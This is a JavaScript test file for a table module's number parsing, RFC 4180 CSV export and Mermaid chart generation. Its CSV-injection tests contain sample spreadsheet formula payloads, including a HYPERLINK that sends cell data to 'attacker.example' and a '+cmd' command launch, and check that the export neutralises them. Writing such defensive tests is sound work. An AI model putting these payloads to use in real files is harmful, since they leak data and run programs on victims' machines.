const { test } = require("node:test");
const assert = require("node:assert/strict");
const { readFileSync } = require("node:fs");
const vm = require("node:vm");

const src = require("../src.cjs");
const ctx = vm.createContext({ marked: require("../../vendor/marked.umd.js"), DOMPurify: { sanitize: html => html }, Intl });
for (const file of ["render.js", "tables.js"]) vm.runInContext(readFileSync(src(file), "utf8"), ctx, { filename: file });
const run = code => vm.runInContext(code, ctx);

// Expected numbers are what a reader reads off the cell: thousands separators and currency signs are formatting,
// k/m/bn/tn are the usual magnitude suffixes, U+2212 is the typographic minus.
for (const [text, expected] of [
  ["1,250", 1250], ["$900", 900], ["€1,234.50", 1234.5], ["7.5K", 7500], ["2m", 2e6], ["1.2bn", 1.2e9], ["3 tn", 3e12],
  ["12%", 12], ["\u22123", -3], ["-3.5", -3.5], ["+4", 4], [".5", 0.5], ["1 250", 1250], ["1\u00a0250", 1250], ["0", 0], ["007", 7],
  ["12 apples", NaN], ["", NaN], ["1,25", NaN], ["3.14.15", NaN], ["N/A", NaN], ["1e5", NaN], ["$", NaN],
]) test(`numberOf(${JSON.stringify(text)})`, () => assert.equal(run(`numberOf(${JSON.stringify(text)})`), expected));

// RFC 4180: CRLF between records, a final CRLF allowed, fields holding a comma, quote or line break are quoted and
// quotes inside them are doubled
for (const [name, rows, expected] of [
  ["plain fields", [["a", "b"], ["1", "2"]], "a,b\r\n1,2\r\n"],
  ["a comma", [["x, y"]], '"x, y"\r\n'],
  ["a quote", [['say "hi"']], '"say ""hi"""\r\n'],
  ["a line break", [["a\nb"]], '"a\nb"\r\n'],
  ["an empty field", [["", "x"]], ",x\r\n"],
]) test(`toCsv: ${name}`, () => assert.equal(run(`toCsv(${JSON.stringify(rows)})`), expected));

// OWASP, "CSV Injection": a spreadsheet reads a cell that starts with =, +, -, @, a tab or a carriage return as a formula, which can fetch
// an address or start a program. Such a cell is written after an apostrophe, which a spreadsheet shows as text; a negative number (digits,
// separators and a percent sign after the minus) stays a number. Then RFC 4180 quoting as above.
for (const [cell, written] of [
  ["=1+1", "'=1+1"], ['=HYPERLINK("https://attacker.example/?x="&A1,"open")', `"'=HYPERLINK(""https://attacker.example/?x=""&A1,""open"")"`],
  ["+cmd|' /C calc'!A0", "'+cmd|' /C calc'!A0"], ["-2+3", "'-2+3"], ["@SUM(1..9)", "'@SUM(1..9)"], ["\t=1+1", "'\t=1+1"], ["\r=1+1", "\"'\r=1+1\""],
  ["-3", "-3"], ["-1,250.5", '"-1,250.5"'], ["-12%", "-12%"], ["a = b", "a = b"], ["", ""],
]) test(`toCsv writes ${JSON.stringify(cell)} so a spreadsheet does not run it`, () => assert.equal(run(`toCsv(${JSON.stringify([[cell, "x"]])})`), written + ",x\r\n"));

// Chart conversion rules (written before the code): the first column labels the rows. One all-numeric column of 2 to 8
// positive values with text labels is a pie of shares; anything else with a numeric column is an xychart, the first
// series as bars and the rest as lines (at most 4 series, 40 rows). Cells need a number in every row to count.
// An xychart's value axis includes 0. With two series or more each plot is named by its column, which Mermaid draws as a legend; one
// series is named by the title.
const sources = rows => run(`tableToMermaid(${JSON.stringify(rows)})`);
for (const [name, rows, expected] of [
  ["a single positive column of text labels is a pie", [["Region", "Share"], ["North", "40"], ["South", "35"], ["West", "25"]],
    'pie showData\n    title Share\n    "North" : 40\n    "South" : 35\n    "West" : 25'],
  ["two numeric columns are a bar and a line", [["Model", "Tokens", "Cost"], ["a", "10", "$5"], ["b", "20", "$7"]],
    'xychart-beta\n    title "Tokens, Cost"\n    x-axis ["a", "b"]\n    y-axis 0 --> 20\n    bar "Tokens" [10, 20]\n    line "Cost" [5, 7]'],
  ["year labels are never a pie", [["Year", "Revenue"], ["2021", "10"], ["2022", "12"]],
    'xychart-beta\n    title "Revenue"\n    x-axis ["2021", "2022"]\n    y-axis 0 --> 12\n    bar [10, 12]'],
  ["a negative value rules out a pie", [["Item", "Delta"], ["a", "5"], ["b", "−3"]],
    'xychart-beta\n    title "Delta"\n    x-axis ["a", "b"]\n    y-axis -3 --> 5\n    bar [5, -3]'],
  ["more than 8 rows is a bar chart", [["Item", "N"], ...Array.from({ length: 9 }, (_, i) => ["r" + i, String(i + 1)])],
    'xychart-beta\n    title "N"\n    x-axis ["r0", "r1", "r2", "r3", "r4", "r5", "r6", "r7", "r8"]\n    y-axis 0 --> 9\n    bar [1, 2, 3, 4, 5, 6, 7, 8, 9]'],
  ["magnitude suffixes, thousands separators and percent signs read as numbers", [["Model", "Tokens", "Share"], ["a", "7.5K", "12%"], ["b", "1,250", "30%"]],
    'xychart-beta\n    title "Tokens"\n    x-axis ["a", "b"]\n    y-axis 0 --> 7500\n    bar [7500, 1250]'],
  ["a column on a comparable scale joins as a line", [["Model", "Prompt", "Reply"], ["a", "1,200", "300"], ["b", "900", "450"]],
    'xychart-beta\n    title "Prompt, Reply"\n    x-axis ["a", "b"]\n    y-axis 0 --> 1200\n    bar "Prompt" [1200, 900]\n    line "Reply" [300, 450]'],
  ["a column ten times smaller than the first is left out", [["Model", "Tokens", "Cost"], ["a", "1,250", "$12"], ["b", "7.5K", "$9"]],
    'xychart-beta\n    title "Tokens"\n    x-axis ["a", "b"]\n    y-axis 0 --> 7500\n    bar [1250, 7500]'],
  ["quotes in labels become apostrophes", [["Name", "N"], ['say "hi"', "1"], ["ok", "2"]],
    'pie showData\n    title N\n    "say \'hi\'" : 1\n    "ok" : 2'],
  ["a column with an empty cell is left out", [["Item", "A", "B", "C"], ["x", "1", "", "3"], ["y", "2", "4", "5"]],
    'xychart-beta\n    title "A, C"\n    x-axis ["x", "y"]\n    y-axis 0 --> 5\n    bar "A" [1, 2]\n    line "C" [3, 5]'],
  ["only the first four series are charted", [["Item", "A", "B", "C", "D", "E"], ["x", "1", "2", "3", "4", "5"], ["y", "2", "3", "4", "5", "6"]],
    'xychart-beta\n    title "A, B, C, D"\n    x-axis ["x", "y"]\n    y-axis 0 --> 5\n    bar "A" [1, 2]\n    line "B" [2, 3]\n    line "C" [3, 4]\n    line "D" [4, 5]'],
  ["the value axis starts at 0, under the smallest bar", [["Area", "Hours", "Share of budget"], ["Deck and expansion joints", "42", "38%"], ["Cables and anchorages", "27", "24%"], ["Piers and foundations", "18", "16%"], ["Drainage", "8", "7%"]],
    'xychart-beta\n    title "Hours, Share of budget"\n    x-axis ["Deck and expansion joints", "Cables and anchorages", "Piers and foundations", "Drainage"]\n    y-axis 0 --> 42\n    bar "Hours" [42, 27, 18, 8]\n    line "Share of budget" [38, 24, 16, 7]'],
  ["a plot is named by its column, so the chart has a legend; quotes in a name become apostrophes", [["Year", 'Sales "net"', "Coût (€)"], ["2021", "10", "8"], ["2022", "12", "9"]],
    `xychart-beta\n    title "Sales 'net', Coût (€)"\n    x-axis ["2021", "2022"]\n    y-axis 0 --> 12\n    bar "Sales 'net'" [10, 12]\n    line "Coût (€)" [8, 9]`],
  ["no numeric column", [["Item", "Note"], ["x", "a"], ["y", "b"]], null],
  ["a single row", [["Item", "N"], ["x", "1"]], null],
  ["more than 40 rows", [["Item", "N"], ...Array.from({ length: 41 }, (_, i) => ["r" + i, "1"])], null],
]) test("tableToMermaid: " + name, () => assert.equal(sources(rows), expected));
